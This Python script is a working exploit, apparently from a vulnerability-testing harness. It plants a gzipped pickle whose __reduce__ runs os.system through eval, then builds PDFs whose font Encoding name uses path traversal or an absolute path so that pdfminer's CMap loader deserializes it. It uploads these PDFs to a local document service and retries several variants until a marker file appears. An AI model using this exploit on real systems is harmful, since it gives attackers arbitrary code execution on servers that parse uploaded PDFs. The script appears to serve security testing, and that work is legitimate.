import sys
import os
import gzip
import pickle
import struct
import time
import urllib.request
import urllib.error
import json
import tempfile

BENIGN = '--benign' in sys.argv

BASE = 'http://127.0.0.1:8000'

def wait_for_server(timeout=10):
    start = time.time()
    while time.time() - start < timeout:
        try:
            r = urllib.request.urlopen(BASE + '/health', timeout=2)
            return True
        except:
            time.sleep(0.3)
    return False

def do_benign():
    wait_for_server()
    data = json.dumps({"documentId": "doc-001"}).encode()
    req = urllib.request.Request(BASE + '/risk-analysis', data=data,
                                 headers={'Content-Type': 'application/json'})
    try:
        resp = urllib.request.urlopen(req, timeout=5)
        body = resp.read().decode()[:200]
        print(f"{resp.status} {body}")
    except urllib.error.HTTPError as e:
        body = e.read().decode()[:200]
        print(f"{e.code} {body}")

if BENIGN:
    do_benign()
    sys.exit(0)

# --- Build malicious pickle ---
# The pickle will create a file in /tmp/vexds_watch/
class Exploit:
    def __reduce__(self):
        return (os.system, ('touch /tmp/vexds_watch/pwned',))

# We need the pickle to work when loaded by CMapDB._load_data
# _load_data does: return type(str(name), (), pickle.loads(gzfile.read()))
# So pickle.loads must return a dict (used as class namespace)
# But for code execution, we use a custom pickled object that runs on unpickle

import io
import pickletools

# Create a pickle that executes code AND returns a valid dict-like result
# We'll use a more sophisticated approach
pickle_payload = b''
# Use pickle protocol to call os.system
# cos\nsystem\n(S'touch /tmp/vexds_watch/pwned'\ntR.
import pickle as _pickle

class ExploitDict(dict):
    def __reduce__(self):
        # Return code that creates the file and then returns an empty dict
        return (eval, ("__import__('os').system('touch /tmp/vexds_watch/pwned') and {} or {}",))

pickle_payload = _pickle.dumps(ExploitDict(), protocol=2)

# Gzip it
gz_buf = io.BytesIO()
with gzip.GzipFile(fileobj=gz_buf, mode='wb') as gz:
    gz.write(pickle_payload)
gz_data = gz_buf.getvalue()

# Place the malicious pickle file where pdfminer will find it
# _load_data looks in:
# 1. os.environ.get("CMAP_PATH", "/usr/share/pdfminer/")
# 2. os.path.join(os.path.dirname(__file__), "cmap")
# The name from PDF can contain path traversal like ../../tmp/evil
# filename = "%s.pickle.gz" % name
# We need to place our file and reference it via path traversal

# Let's place the pickle in /tmp/ and use path traversal from cmap dir
# The cmap dir is something like /usr/lib/python3.x/site-packages/pdfminer/cmap/
# Or from CMAP_PATH=/usr/share/pdfminer/
# We'll place it in /tmp/exploit.pickle.gz and traverse from cmap dir

pickle_filename = 'exploit'
pickle_path = '/tmp/' + pickle_filename + '.pickle.gz'
with open(pickle_path, 'wb') as f:
    f.write(gz_data)

# Also try placing in a location accessible from CMAP_PATH
# CMAP_PATH default is /usr/share/pdfminer/
# path = os.path.join("/usr/share/pdfminer/", "../../../../tmp/exploit.pickle.gz")
# That resolves to /tmp/exploit.pickle.gz - good!

# The CMap name in the PDF needs to be a path traversal string
# When the font's Encoding is a name like /../../../../tmp/exploit
# pdfminer will try to load that as a CMap

# Let's figure out the pdfminer cmap directory
import pdfminer
pdfminer_dir = os.path.dirname(pdfminer.__file__)
cmap_dir = os.path.join(pdfminer_dir, 'cmap')
print(f"pdfminer cmap dir: {cmap_dir}")

# Calculate relative path from cmap_dir to /tmp/
# We need: os.path.join(cmap_dir, name + ".pickle.gz") to resolve to /tmp/exploit.pickle.gz
# Use absolute-ish traversal
rel_path = os.path.relpath('/tmp/' + pickle_filename, cmap_dir)
print(f"Relative traversal path: {rel_path}")
# This gives something like ../../../tmp/exploit

# Also try from /usr/share/pdfminer/
rel_path2 = os.path.relpath('/tmp/' + pickle_filename, '/usr/share/pdfminer/')
print(f"Relative traversal path from CMAP_PATH: {rel_path2}")

# We'll use the traversal path as CMap name in our PDF
cmap_name = rel_path  # e.g. ../../../tmp/exploit

# Now build a minimal PDF that uses this CMap name as font encoding
# The key is to make pdfminer try to load this CMap

def build_malicious_pdf(cmap_traversal_name):
    """Build a minimal PDF that triggers CMap loading with traversal name."""
    
    # We need a font with Encoding set to our traversal CMap name
    # When pdfminer processes text with this font, it will try to load the CMap
    
    # PDF structure:
    # 1. Catalog -> Pages -> Page -> Contents (stream with text operations)
    # Page has Resources with Font that references our malicious CMap
    
    objects = {}
    
    # Object 1: Catalog
    objects[1] = b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n'
    
    # Object 2: Pages
    objects[2] = b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n'
    
    # Object 3: Page
    objects[3] = b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj\n'
    
    # Object 4: Font with malicious CMap encoding
    # Using Type0 font with Encoding pointing to our CMap
    cmap_bytes = cmap_traversal_name.encode('latin-1')
    objects[4] = b'4 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /MaliciousFont /Encoding /' + cmap_bytes + b' /DescendantFonts [5 0 R] >>\nendobj\n'
    
    # Object 5: CIDFont
    objects[5] = b'5 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>\nendobj\n'
    
    # Object 6: Content stream - just show some text with font F1
    content = b'BT /F1 12 Tf (Hello) Tj ET'
    objects[6] = b'6 0 obj\n<< /Length ' + str(len(content)).encode() + b' >>\nstream\n' + content + b'\nendstream\nendobj\n'
    
    # Build PDF
    pdf = b'%PDF-1.4\n'
    offsets = {}
    for obj_num in sorted(objects.keys()):
        offsets[obj_num] = len(pdf)
        pdf += objects[obj_num]
    
    # Cross-reference table
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(max(objects.keys()) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max(objects.keys()) + 1):
        if i in offsets:
            pdf += f'{offsets[i]:010d} 00000 n \n'.encode()
        else:
            pdf += b'0000000000 00000 f \n'
    
    pdf += b'trailer\n<< /Size ' + str(max(objects.keys()) + 1).encode() + b' /Root 1 0 R >>\nstartxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    
    return pdf

pdf_data = build_malicious_pdf(cmap_name)

# Save PDF to a temp file
pdf_path = '/tmp/malicious_test.pdf'
with open(pdf_path, 'wb') as f:
    f.write(pdf_data)

print(f"PDF size: {len(pdf_data)} bytes")
print(f"Pickle at: {pickle_path}")
print(f"CMap name in PDF: {cmap_name}")

# Wait for server
wait_for_server()

# Upload the PDF via multipart form upload to /documents
import mimetypes

def multipart_upload(url, filepath, filename):
    boundary = '----WebKitFormBoundary7MA4YWxkTrZu0gW'
    
    with open(filepath, 'rb') as f:
        file_data = f.read()
    
    body = b''
    body += ('--' + boundary + '\r\n').encode()
    body += (f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n').encode()
    body += b'Content-Type: application/pdf\r\n'
    body += b'\r\n'
    body += file_data
    body += b'\r\n'
    body += ('--' + boundary + '--\r\n').encode()
    
    req = urllib.request.Request(
        url,
        data=body,
        headers={
            'Content-Type': f'multipart/form-data; boundary={boundary}',
        }
    )
    
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.status, resp.read().decode()[:500]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:500]
    except Exception as e:
        return 0, str(e)

# Upload the malicious PDF
status, body = multipart_upload(BASE + '/documents', pdf_path, 'malicious_test.pdf')
print(f"Upload response: {status} {body}")

# The upload triggers index_pdf which uses PDFPlumberLoader -> pdfminer
# pdfminer will process the page and try to load the CMap, triggering pickle deserialization

# Also try directly extracting the PDF text (which also uses pdfminer via pdfplumber)
# by triggering risk analysis on the uploaded document
time.sleep(1)

# Get document list to find our uploaded doc
try:
    resp = urllib.request.urlopen(BASE + '/documents', timeout=5)
    docs = json.loads(resp.read().decode())
    print(f"Documents: {json.dumps(docs, indent=2)[:500]}")
except Exception as e:
    print(f"List docs error: {e}")

# Try risk analysis which calls extract_pdf_text -> pdfplumber -> pdfminer
try:
    data = json.dumps({"documentId": ""}).encode()
    req = urllib.request.Request(BASE + '/risk-analysis', data=data,
                                 headers={'Content-Type': 'application/json'})
    resp = urllib.request.urlopen(req, timeout=10)
    print(f"Risk analysis: {resp.status} {resp.read().decode()[:300]}")
except urllib.error.HTTPError as e:
    print(f"Risk analysis error: {e.code} {e.read().decode()[:300]}")
except Exception as e:
    print(f"Risk analysis error: {e}")

# Check if the exploit worked
time.sleep(1)
result_path = '/tmp/vexds_watch/pwned'
if os.path.exists(result_path):
    print("SUCCESS: Exploit file created!")
else:
    print("File not yet created, trying alternative approaches...")
    
    # Try with different PDF structures that more reliably trigger CMap loading
    # The issue might be that pdfplumber/pdfminer doesn't process text ops in a way
    # that triggers CMap lookup. Let's try with a CMap stream reference instead.
    
    # Alternative: Use /ToUnicode or /Encoding with a name that triggers _load_data
    # In pdfminer, when processing a Type0 font, it looks up the Encoding as a CMap name
    # via CMapDB.get_cmap() which calls _load_data()
    
    # Let's also try setting CMAP_PATH to /tmp to simplify traversal
    # But we can't change env vars of the running server...
    
    # Try another PDF structure - Type1 font with Encoding name
    def build_pdf_v2(cmap_name):
        """Alternative PDF with CMap reference that triggers loading."""
        cmap_bytes = cmap_name.encode('latin-1')
        
        # Use a simpler approach - just reference the CMap in encoding
        objs = {}
        
        objs[1] = b'1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n'
        objs[2] = b'2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n'
        
        # Page with font resource
        objs[3] = b'3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 5 0 R/Resources<</Font<</F1 4 0 R>>>>>>endobj\n'
        
        # Type0 font - Encoding is the CMap name
        objs[4] = b'4 0 obj<</Type/Font/Subtype/Type0/BaseFont/Test/Encoding/' + cmap_bytes + b'/DescendantFonts[6 0 R]>>endobj\n'
        
        # Content stream with text
        stream = b'BT\n/F1 12 Tf\n100 700 Td\n<0048> Tj\nET'
        objs[5] = b'5 0 obj<</Length ' + str(len(stream)).encode() + b'>>stream\n' + stream + b'\nendstream\nendobj\n'
        
        # CIDFont descendant
        objs[6] = b'6 0 obj<</Type/Font/Subtype/CIDFontType2/BaseFont/Test/CIDSystemInfo<</Registry(Adobe)/Ordering(Identity)/Supplement 0>>/W[0[600]]>>endobj\n'
        
        pdf = b'%PDF-1.4\n%\xe2\xe3\xcf\xd3\n'
        positions = {}
        for n in sorted(objs):
            positions[n] = len(pdf)
            pdf += objs[n]
        
        xref_pos = len(pdf)
        pdf += b'xref\n0 ' + str(max(objs) + 1).encode() + b'\n'
        pdf += b'0000000000 65535 f \n'
        for i in range(1, max(objs) + 1):
            pdf += f'{positions.get(i, 0):010d} 00000 n \n'.encode()
        
        pdf += b'trailer<</Size ' + str(max(objs) + 1).encode() + b'/Root 1 0 R>>\n'
        pdf += b'startxref\n' + str(xref_pos).encode() + b'\n%%EOF'
        return pdf
    
    pdf2 = build_pdf_v2(cmap_name)
    pdf_path2 = '/tmp/malicious_test2.pdf'
    with open(pdf_path2, 'wb') as f:
        f.write(pdf2)
    
    status2, body2 = multipart_upload(BASE + '/documents', pdf_path2, 'malicious_test2.pdf')
    print(f"Upload v2 response: {status2} {body2}")
    
    time.sleep(2)
    
    if os.path.exists(result_path):
        print("SUCCESS v2: Exploit file created!")
    else:
        print("Trying with absolute path approach...")
        
        # Try using CMAP_PATH which defaults to /usr/share/pdfminer/
        # If that doesn't exist, only the package cmap dir is checked
        # From package cmap dir, we need relative path to /tmp/
        
        # Also try: the name itself can start with / for absolute path?
        # os.path.join(directory, filename) where filename has /
        # Actually os.path.join('/usr/share/pdfminer/', '/tmp/exploit.pickle.gz') = '/tmp/exploit.pickle.gz'
        # So if we use name = '/tmp/exploit', filename becomes '/tmp/exploit.pickle.gz'
        # and os.path.join(anything, '/tmp/exploit.pickle.gz') = '/tmp/exploit.pickle.gz'!
        
        abs_cmap_name = '/tmp/exploit'
        pdf3 = build_pdf_v2(abs_cmap_name)
        pdf_path3 = '/tmp/malicious_test3.pdf'
        with open(pdf_path3, 'wb') as f:
            f.write(pdf3)
        
        status3, body3 = multipart_upload(BASE + '/documents', pdf_path3, 'malicious_test3.pdf')
        print(f"Upload v3 (abs path) response: {status3} {body3}")
        
        time.sleep(2)
        if os.path.exists(result_path):
            print("SUCCESS v3: Exploit file created!")
        else:
            print("Checking if pickle file exists and is valid...")
            print(f"Pickle exists: {os.path.exists(pickle_path)}")
            # Try to manually verify the pickle works
            try:
                with gzip.open(pickle_path, 'rb') as f:
                    content = f.read()
                    print(f"Pickle content length: {len(content)}")
                    # Don't actually unpickle here - just verify it's valid
            except Exception as e:
                print(f"Pickle read error: {e}")

print("Done.")
